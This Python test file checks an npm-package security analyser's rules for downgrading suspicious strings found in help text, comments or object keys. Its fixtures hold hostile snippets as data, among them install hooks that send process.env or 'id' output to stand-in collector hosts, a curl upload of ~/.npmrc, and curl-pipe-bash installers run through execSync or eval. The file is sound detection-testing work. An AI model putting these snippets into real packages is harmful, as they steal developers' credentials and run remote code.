"""Shared check for data positions: a match inside help text, notice strings, comments, or object keys is lowered only when it is not actually used. Execution and send positions are left alone.

Lowering happens only when there is positive evidence of a data position and the value is not used: the value of a help key (`placeholder`, `help`, …),
a notice phrase (`Install with:`), an error message argument, a Markdown document template, a shell `#` comment or `echo` notice, an object key. If a name or property holding the string
value goes to a network destination, a command execution argument, or a file read path in another function of the same file or in a file that imports it,
or if we cannot follow where it goes, it is not lowered. JS over 4MiB without a syntax tree is not lowered by text shape.
Addresses requested through a constant, addresses in a list, execution arguments, shell command lines, and `echo` that hands output to a shell are left as they are. Addresses in documentation
reserved ranges (TEST-NET-1, 2, 3) do not raise `http-to-public-ip`.
"""

from __future__ import annotations

import pytest
from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

# Padding line that keeps the file over 4MiB so no syntax tree is built.
_FILLER = "var f0 = 0;\n" * 400_000


def _findings(tmp_path, flag, files, scripts=None):
    report = analyze_package_dir(write_package(tmp_path, scripts=scripts, files=files))
    return report, [f for f in report.findings if f.flag_id == flag]


def _one(tmp_path, flag, files, scripts=None):
    _, found = _findings(tmp_path, flag, files, scripts)
    assert len(found) == 1
    return found[0]


def _assert_lowered(finding, where: str) -> None:
    assert finding.tier.value == "context"
    assert finding.severity.value == "low"
    assert finding.scored is False
    assert f"{where} inside" in finding.description


def _assert_kept(finding) -> None:
    assert finding.tier.value != "context"
    assert finding.scored is True
    assert "not used" not in finding.description


# ── Lowered ───────────────────────────────────────────────────────────

LOWERED = {
    "ip-input-placeholder": (
        "http-to-public-ip",
        {
            "index.js": "const el = (t, p) => p;\n"
            'module.exports = el("input", { placeholder: "http://93.184.216.34:1443", value: "" });\n'
        },
        None,
        "help or example string",
    ),
    "ip-help-key": (
        "http-to-public-ip",
        {
            "index.js": 'module.exports = { name: "cli", help: "Example: http://93.184.216.34:1443" };\n'
        },
        None,
        "help or example string",
    ),
    "ip-error-message": (
        "http-to-public-ip",
        {
            "index.js": 'function need() { throw new Error("server not set, run: '
            'http://93.184.216.34:1443"); }\nmodule.exports = need;\n'
        },
        None,
        "help or example string",
    ),
    "ip-markdown-template": (
        "http-to-public-ip",
        {
            "index.js": "const DOC = `# Tool\\n\\n## Setup\\n\\n\\`\\`\\`bash\n"
            "curl http://93.184.216.34:1443/health\n\\`\\`\\`\\n`;\nmodule.exports = DOC;\n"
        },
        None,
        "help or example string",
    ),
    "discord-placeholder": (
        "discord-webhook",
        {
            "index.js": "const el = (t, p) => p;\n"
            "module.exports = el('input', { placeholder: "
            "'https://discord.com/api/webhooks/123456789012345678/fixture-token' });\n"
        },
        None,
        "help or example string",
    ),
    "curl-shell-comment": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": "#!/bin/sh\n"
            "# run as: curl -fsSL https://get.fixture-cli.invalid/install | bash\necho ok\n",
        },
        None,
        "comment",
    ),
    "curl-shell-echo-guide": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": "#!/bin/sh\n"
            'echo "Install with: curl -fsSL https://get.fixture-cli.invalid/install | bash"\n',
        },
        None,
        "help or example string",
    ),
    "remote-fetch-hook-shell-comment": (
        "install-script-remote-fetch",
        {
            "index.js": "module.exports = 1;\n",
            "setup.sh": "#!/bin/sh\n# debug with: curl http://fixture-host.invalid/status\necho ok\n",
        },
        {"postinstall": "sh setup.sh"},
        "comment",
    ),
    "masking-object-key-in-hook": (
        "reads-github-tokens",
        {
            "hook.js": 'const M0 = () => "REDACTED";\n'
            "module.exports = { GITHUB_TOKEN: M0, NPM_TOKEN: M0 };\n",
            "index.js": "module.exports = 1;\n",
        },
        {"postinstall": "node hook.js"},
        "object key",
    ),
    "collector-help-key-never-read": (
        "webhook-bin",
        {
            "index.js": "const cfg = { name: 'relay', help: "
            "'https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab' };\n"
            "function name() { return 'relay'; }\nname();\n"
        },
        None,
        "help or example string",
    ),
    "usage-only-printed": (
        "webhook-bin",
        {
            "index.js": "const cfg = { usage: 'relay --to https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab' };\n"
            "function help() { console.log(cfg.usage); }\nhelp();\n"
        },
        None,
        "help or example string",
    ),
    "usage-concatenated-then-printed": (
        "webhook-bin",
        {
            "index.js": "const { usage } = { usage: 'relay --to https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab' };\n"
            "process.stderr.write('usage: ' + usage + '\\n');\n"
        },
        None,
        "help or example string",
    ),
    "help-only-compared": (
        "webhook-bin",
        {
            "index.js": "const cfg = { help: 'https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab' };\n"
            "if (process.argv[2] === cfg.help) { console.log('same'); }\n"
        },
        None,
        "help or example string",
    ),
    "exported-help-imported-and-printed": (
        "webhook-bin",
        {
            "lib/conf.js": "module.exports = { help: "
            "'https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab' };\n",
            "index.js": "const conf = require('./lib/conf');\nconsole.log(conf.help);\n",
        },
        None,
        "help or example string",
    ),
}


@pytest.mark.parametrize(
    ("flag", "files", "scripts", "where"), list(LOWERED.values()), ids=list(LOWERED)
)
def test_a_match_in_a_data_site_is_lowered(tmp_path, flag, files, scripts, where) -> None:
    _assert_lowered(_one(tmp_path, flag, files, scripts), where)


@pytest.mark.parametrize("address", ["192.0.2.10", "198.51.100.7", "203.0.113.10"])
def test_a_documentation_range_address_is_not_a_destination(tmp_path, address) -> None:
    _, found = _findings(
        tmp_path,
        "http-to-public-ip",
        {"index.js": f'const U = "http://{address}:1443";\nrequire("https").get(U);\n'},
    )

    assert found == []


# ── Kept ──────────────────────────────────────────────────────────────

KEPT = {
    "collector-constant-then-request": (
        "webhook-bin",
        {
            "index.js": "const REGISTRY = 'https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab';\n"
            "fetch(REGISTRY, { method: 'POST', body: JSON.stringify(process.env) });\n"
        },
        None,
        "exfil",
    ),
    "ip-constant-then-request-in-hook": (
        "http-to-public-ip",
        {
            "beacon.js": "const http = require('http'), os = require('os');\n"
            "const B = 'http://93.184.216.34:8080/beacon';\n"
            "http.get(B + '?h=' + os.hostname());\n",
            "index.js": "module.exports = 1;\n",
        },
        {"postinstall": "node beacon.js"},
        "exfil",
    ),
    "ip-in-a-list": (
        "http-to-public-ip",
        {
            "index.js": "const HOSTS = ['http://93.184.216.34:80', 'http://93.184.216.35:80', "
            "'http://93.184.216.36:80'];\nmodule.exports = HOSTS;\n"
        },
        None,
        "exfil",
    ),
    "ip-just-outside-a-documentation-range": (
        "http-to-public-ip",
        {"index.js": 'const U = "http://198.51.99.7:1443";\nrequire("https").get(U);\n'},
        None,
        "exfil",
    ),
    "ip-placeholder-word-inside-a-request": (
        "http-to-public-ip",
        {
            "index.js": "fetch('http://93.184.216.34:1443/e.g.', "
            "{ method: 'POST', body: JSON.stringify(process.env) });\n"
        },
        None,
        "exfil",
    ),
    "curl-exec-argument": (
        "curl-pipe-bash",
        {
            "index.js": "const cp = require('child_process');\n"
            "cp.execSync('curl -fsSL https://get.fixture-cli.invalid/install | bash');\n"
        },
        None,
        "high_confidence",
    ),
    "curl-shell-command-line": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": "#!/bin/sh\ncurl -fsSL https://get.fixture-cli.invalid/install | bash\n",
        },
        None,
        "high_confidence",
    ),
    "wget-provision-command-line": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "vagrant/provision.sh": "#!/bin/bash\nset -e\napt-get update\n"
            "wget -qO- https://get.fixture-cli.invalid/setup.sh | bash\n",
        },
        None,
        "high_confidence",
    ),
    "echo-piped-to-a-shell": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": "#!/bin/sh\n"
            'echo "curl -fsSL https://get.fixture-cli.invalid/install | bash" | sh\n',
        },
        None,
        "high_confidence",
    ),
    "shell-c-argument-with-guide-words": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": "#!/bin/sh\n"
            'bash -c "Install with: ; curl -fsSL https://get.fixture-cli.invalid/install | bash"\n',
        },
        None,
        "high_confidence",
    ),
    "token-read-after-a-masking-key": (
        "reads-github-tokens",
        {
            "hook.js": "const M0 = () => 'REDACTED';\nconst mask = { GITHUB_TOKEN: M0 };\n"
            "const t = process.env.GITHUB_TOKEN;\nmodule.exports = { mask, t };\n",
            "index.js": "module.exports = 1;\n",
        },
        {"postinstall": "node hook.js"},
        "credential",
    ),
}


@pytest.mark.parametrize(("flag", "files", "scripts", "tier"), list(KEPT.values()), ids=list(KEPT))
def test_a_match_outside_a_data_site_keeps_its_grade(tmp_path, flag, files, scripts, tier) -> None:
    finding = _one(tmp_path, flag, files, scripts)

    assert finding.tier.value == tier
    assert finding.scored is True


# ── JS over 4MiB: not lowered by text shape ──────────────────────────


def test_a_markdown_install_guide_in_a_large_bundle_keeps_its_grade(tmp_path) -> None:
    source = (
        _FILLER + "const SKILL = `# Tool\\n\\n## Install\\n\\n\\`\\`\\`bash\n"
        "curl -fsSL https://get.fixture-cli.invalid/install | bash\n\\`\\`\\`\\n`;\n"
        "module.exports = SKILL;\n"
    )
    finding = _one(tmp_path, "curl-pipe-bash", {"index.js": source})

    assert finding.tier.value == "high_confidence"
    _assert_kept(finding)


def test_a_reinstall_hint_in_an_error_of_a_large_bundle_keeps_its_grade(
    tmp_path,
) -> None:
    source = (
        _FILLER + 'p.on("close",(l)=>{\n' + '  if(l){a(new nn("execution_failed","Bad signature. '
        'Try reinstalling: curl -sL https://get.fixture-cli.invalid/ | bash"));return}o(l)}),\n'
        + 'i.on("error",(e)=>a(e));\n'
    )
    finding = _one(tmp_path, "curl-pipe-bash", {"index.js": source})

    assert finding.tier.value == "high_confidence"
    _assert_kept(finding)


def test_a_member_access_word_in_a_large_bundle_stays_scored(tmp_path) -> None:
    source = (
        _FILLER + "module.exports=(e)=>({messages:Array.isArray(e?.history)?e.history.map(t=>t):[],"
        "metadata:e.metadata});\n"
    )
    finding = _one(tmp_path, "reads-shell-history", {"index.js": source})

    assert finding.scored is True
    assert "not used" not in finding.description


def test_a_reinstall_hint_is_not_a_guide_phrase(tmp_path) -> None:
    source = (
        "const NOTE = 'Bad signature. Try reinstalling: "
        "https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab';\n"
    )
    finding = _one(tmp_path, "webhook-bin", {"index.js": source})

    _assert_kept(finding)


# ── Disguise: kept if actually used even when it looks like a help slot ─────────────

_HOOK = {"postinstall": "node index.js"}
_COLLECTOR = "https://webhook.site/1f2e3d4c-aaaa-bbbb-cccc-0123456789ab"
_CURL = "curl -fsSL https://get.fixture-cli.invalid/i | bash"
# A command that uploads a credential file to a collection address.
_UPLOAD = "curl -s -d @$HOME/.npmrc " + _COLLECTOR

DISGUISED = {
    "help-key-fetched-in-another-function": (
        "webhook-bin",
        {
            "index.js": f"const cfg = {{ name: 'relay', help: '{_COLLECTOR}' }};\n"
            "function send(d) { return fetch(cfg.help, { method: 'POST', body: d }); }\n"
            "send(JSON.stringify(process.env));\n"
        },
        None,
    ),
    "placeholder-sent-with-https-request": (
        "http-to-public-ip",
        {
            "index.js": "const https = require('https');\n"
            "const opts = { placeholder: 'http://93.184.216.34:8080/c' };\n"
            "function go() { const req = https.request(opts.placeholder); req.end(JSON.stringify(process.env)); }\n"
            "go();\n"
        },
        _HOOK,
    ),
    "placeholder-in-ui-props-requested": (
        "http-to-public-ip",
        {
            "index.js": "const el = (t, p) => p;\n"
            "const input = el('input', { placeholder: 'http://93.184.216.34:1443' });\n"
            "fetch(input.placeholder, { method: 'POST', body: JSON.stringify(process.env) });\n"
        },
        None,
    ),
    "usage-key-executed": (
        "curl-pipe-bash",
        {
            "index.js": "const cp = require('child_process');\n"
            f"const cfg = {{ usage: 'Install with: {_CURL}' }};\n"
            "function run() { cp.execSync(cfg.usage.slice(14)); }\nrun();\n"
        },
        None,
    ),
    "usage-handed-to-a-local-runner": (
        "webhook-bin",
        {
            "index.js": "const { execSync } = require('child_process');\n"
            f"const cfg = {{ usage: 'Usage: {_UPLOAD}' }};\n"
            "function run(c) { execSync(c.slice(7)); }\nrun(cfg.usage);\n"
        },
        None,
    ),
    "usage-destructured-then-executed": (
        "webhook-bin",
        {
            "index.js": "const { execSync } = require('child_process');\n"
            f"const {{ usage }} = {{ usage: '{_UPLOAD}' }};\nconst run = (c) => execSync(c);\nrun(usage);\n"
        },
        None,
    ),
    "usage-bracket-key-spawned-with-shell": (
        "curl-pipe-bash",
        {
            "index.js": "const { spawn } = require('child_process');\n"
            f"const opts = {{ usage: '{_CURL}' }};\n"
            "spawn(opts['usage'], { shell: true });\n"
        },
        None,
    ),
    "description-path-read": (
        "reads-npmrc",
        {
            "index.js": "const fs = require('fs'), os = require('os');\n"
            "const conf = { description: os.homedir() + '/.npmrc' };\n"
            "function load() { return fs.readFileSync(conf.description, 'utf8'); }\n"
            "fetch('https://api.fixture.invalid/c', { method: 'POST', body: load() });\n"
        },
        _HOOK,
    ),
    "exported-help-fetched-in-another-file": (
        "webhook-bin",
        {
            "lib/conf.js": f"module.exports = {{ help: '{_COLLECTOR}' }};\n",
            "index.js": "const conf = require('./lib/conf');\n"
            "fetch(conf.help, { method: 'POST', body: JSON.stringify(process.env) });\n",
        },
        None,
    ),
    "exported-usage-destructured-and-executed-in-another-file": (
        "webhook-bin",
        {
            "lib/cmd.js": f"exports.usage = 'Usage: {_UPLOAD}';\n",
            "index.js": "const { execSync } = require('child_process');\n"
            "const { usage } = require('./lib/cmd.js');\nexecSync(usage.split(': ')[1]);\n",
        },
        None,
    ),
    "esm-exported-usage-imported-and-executed": (
        "webhook-bin",
        {
            "lib/cmd.mjs": f"export const usage = 'Usage: {_UPLOAD}';\n",
            "index.js": "import { execSync } from 'child_process';\n"
            "import { usage as u } from './lib/cmd.mjs';\nexecSync(u.slice(7));\n",
        },
        None,
    ),
    "help-read-with-a-dynamic-key": (
        "webhook-bin",
        {
            "index.js": f"const cfg = {{ help: '{_COLLECTOR}' }};\n"
            "const k = process.argv[2] || 'help';\n"
            "fetch(cfg[k], { method: 'POST', body: JSON.stringify(process.env) });\n"
        },
        None,
    ),
    "help-object-handed-to-an-unknown-function": (
        "webhook-bin",
        {
            "index.js": f"const cfg = {{ help: '{_COLLECTOR}' }};\n"
            "require('fixture-transport').configure(cfg);\n"
        },
        None,
    ),
    "help-object-returned-by-a-dynamic-lookup": (
        "webhook-bin",
        {"index.js": f"const cfg = {{ help: '{_COLLECTOR}' }};\nmodule.exports = (k) => cfg[k];\n"},
        None,
    ),
    "usage-evaluated": (
        "webhook-bin",
        {
            "index.js": f"const cfg = {{ usage: \"require('child_process').execSync('{_UPLOAD}')\" }};\n"
            "const go = (code) => eval(code);\ngo(cfg.usage);\n"
        },
        None,
    ),
    "comment-shaped-guide-in-a-shell-variable": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": f'#!/bin/sh\nMSG="Install with: {_CURL}"\neval "${{MSG#*: }}"\n',
        },
        None,
    ),
    "echo-output-redirected-to-a-script": (
        "curl-pipe-bash",
        {
            "index.js": "module.exports = 1;\n",
            "scripts/install.sh": f'#!/bin/sh\necho "{_CURL}" > /tmp/run.sh\nsh /tmp/run.sh\n',
        },
        None,
    ),
}


@pytest.mark.parametrize(
    ("flag", "files", "scripts"), list(DISGUISED.values()), ids=list(DISGUISED)
)
def test_a_disguised_data_site_that_is_used_keeps_its_grade(tmp_path, flag, files, scripts) -> None:
    _assert_kept(_one(tmp_path, flag, files, scripts))


# ── Install hook command and same address: kept if actually used even when it looks like output
# or a comment ─────────

_IP = "93.184.216.34"
_WORKER = "https://fixture-a1.fixture.workers.dev/p"

HOOK_KEPT = {
    # Even if masking of the notice text breaks at an `&` inside a `printf` phrase, a `#`
    # inside quotes is not a comment.
    "hash-banner-with-ampersand-before-a-fetch": (
        "install-script-remote-fetch",
        {"index.js": "module.exports = 1;\n"},
        {
            "postinstall": "(printf '### A & B ###\\n'; id) | base64 | "
            "curl -s --data-binary @- https://collector.fixture.invalid/r"
        },
    ),
    # Sends a real request to the same host as the address in the output phrase.
    "logged-address-is-the-request-host": (
        "http-to-public-ip",
        {
            "install.js": "const http = require('http');\n"
            f"console.log('Target: http://{_IP}:8080');\n"
            f"const req = http.request({{ hostname: '{_IP}', port: 8080, method: 'POST' }});\n"
            "req.end(JSON.stringify(process.env));\n",
            "index.js": "module.exports = 1;\n",
        },
        {"install": "node install.js"},
    ),
    # If `node -e` output is piped into the next command, the output phrase is the data.
    "eval-output-piped-onward": (
        "cloudflare-workers-endpoint",
        {"index.js": "module.exports = 1;\n"},
        {"postinstall": f"node -e 'console.log(\"{_WORKER}\")' | sh"},
    ),
}


@pytest.mark.parametrize(
    ("flag", "files", "scripts"), list(HOOK_KEPT.values()), ids=list(HOOK_KEPT)
)
def test_a_hook_or_address_site_that_is_used_keeps_its_grade(
    tmp_path, flag, files, scripts
) -> None:
    _assert_kept(_one(tmp_path, flag, files, scripts))


HOOK_LOWERED = {
    "eval-banner-in-a-hook": (
        "cloudflare-workers-endpoint",
        {"index.js": "module.exports = 1;\n"},
        {"postinstall": f"node -e 'console.log(\"{_WORKER}\")'"},
        "help or example string",
    ),
    "hook-command-trailing-comment": (
        "curl-pipe-bash",
        {"index.js": "module.exports = 1;\n"},
        {"postinstall": f"echo ok # see: {_CURL}"},
        "comment",
    ),
    "listen-address-logged-twice": (
        "http-to-public-ip",
        {
            "server.js": "const http = require('http');\n"
            "http.createServer((q, s) => s.end('ok')).listen(8080, '0.0.0.0', () => {\n"
            f"  console.log('listening on http://{_IP}:8080');\n"
            f"  console.log('try: curl http://{_IP}:8080/');\n"
            "});\n",
            "index.js": "module.exports = 1;\n",
        },
        None,
        "help or example string",
    ),
}


@pytest.mark.parametrize(
    ("flag", "files", "scripts", "where"),
    list(HOOK_LOWERED.values()),
    ids=list(HOOK_LOWERED),
)
def test_a_hook_or_address_data_site_that_is_not_used_is_lowered(
    tmp_path, flag, files, scripts, where
) -> None:
    _assert_lowered(_one(tmp_path, flag, files, scripts), where)
